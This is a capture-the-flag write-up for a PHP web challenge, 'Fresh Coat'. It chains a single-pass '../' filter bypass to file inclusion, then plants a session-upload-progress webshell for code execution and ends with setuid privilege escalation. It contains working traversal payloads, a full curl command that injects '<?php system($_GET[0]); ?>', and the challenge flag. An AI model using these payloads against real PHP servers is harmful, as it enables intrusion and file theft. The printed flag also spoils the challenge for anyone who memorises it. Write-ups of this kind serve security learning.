# Fresh Coat

**Category:** web (hard)
**Flag:** `TUCTF{fr3sh_c04t_s4m3_rust_776abb18}`

A hand-written PHP site (no framework) with two separate bugs that chain into RCE:

1. `print.php` **includes** the file it's given (so PHP in it runs), and its path-traversal filter strips `../` only once.
2. PHP writes a session file to disk via `PHP_SESSION_UPLOAD_PROGRESS`, with no sanitization, even though the app never uses sessions.

Write a PHP payload into a session file, include it through the traversal bug, done.

## 1. Recon

Normal pages plus `print.php?issue=2026-11-new-site.txt` showing "clean" copies of newsletters. A hidden (`display:none`) footer link to `/members/roster.php` is a dead end ("Members only. Ask Coach Kim.").

## 2. Path traversal

`?issue=../index.php` and `?issue=../../../../etc/passwd` both return "No such issue." — the filter is doing `str_replace('../', '', $issue)` once (non-recursive). Classic bypass: `....//` → after one `../` is removed, a clean `../` is left.

```
print.php?issue=....//....//....//....//etc/passwd
```

returned `/etc/passwd`, including `flag:x:1337:1337::/home/flag:/usr/sbin/nologin`.

Crucially, requesting `....//....//....//....//var/www/html/index.php` returned the **rendered HTML**, not source — so `print.php` is doing `include()`, i.e. it executes PHP. Anything PHP we can drop into a reachable file runs.

## 3. Find the session path

Read `php.ini` through the same LFI:

```
print.php?issue=....//....//....//....//usr/local/etc/php/php.ini
```

→ `session.save_path = "/var/lib/php/rivets"` (non-standard — that's why `/tmp` attempts failed).

## 4. PHP_SESSION_UPLOAD_PROGRESS → RCE

A `multipart/form-data` POST with a field literally named `PHP_SESSION_UPLOAD_PROGRESS` plus a file upload makes PHP start a session and write the field's **raw value** into `sess_<PHPSESSID>`. Put a webshell in that value:

```bash
curl.exe -v --limit-rate 15k -b 'PHPSESSID=flagrun1' \
  --form-string 'PHP_SESSION_UPLOAD_PROGRESS=<?php system($_GET[0]); ?>' \
  -F 'file=@bigfile1.txt' \
  https://<instance>/
```

- Fixed `PHPSESSID` so we know the filename (`sess_flagrun1`).
- `--form-string` (not `-F`) is required — `-F` parses the `;` in `system(...);` and breaks the payload.
- `--limit-rate` + a ~5 MB dummy file keeps the upload alive long enough to read the session file before cleanup.

Then, while the upload runs, include it:

```
print.php?issue=....//....//....//....//var/lib/php/rivets/sess_flagrun1&0=id
```

→ `uid=33(www-data) ...` — code runs as www-data. (For `2>&1` in the query, encode as `2%3E%261`.)

## 5. Privesc → flag

`/home/flag` is `700`, owned by `flag`; www-data can't read it. Look for setuid binaries:

```
0=find+/+-perm+-4000+-type+f+2%3E%2Fdev%2Fnull
```

→ a non-standard `/readflag` (setuid to the `flag` user). Run it:

```
0=/readflag
```

```flag
TUCTF{fr3sh_c04t_s4m3_rust_776abb18}
```

Full chain and notes in [`fresh-coat-writeup.txt`](fresh-coat-writeup.txt).
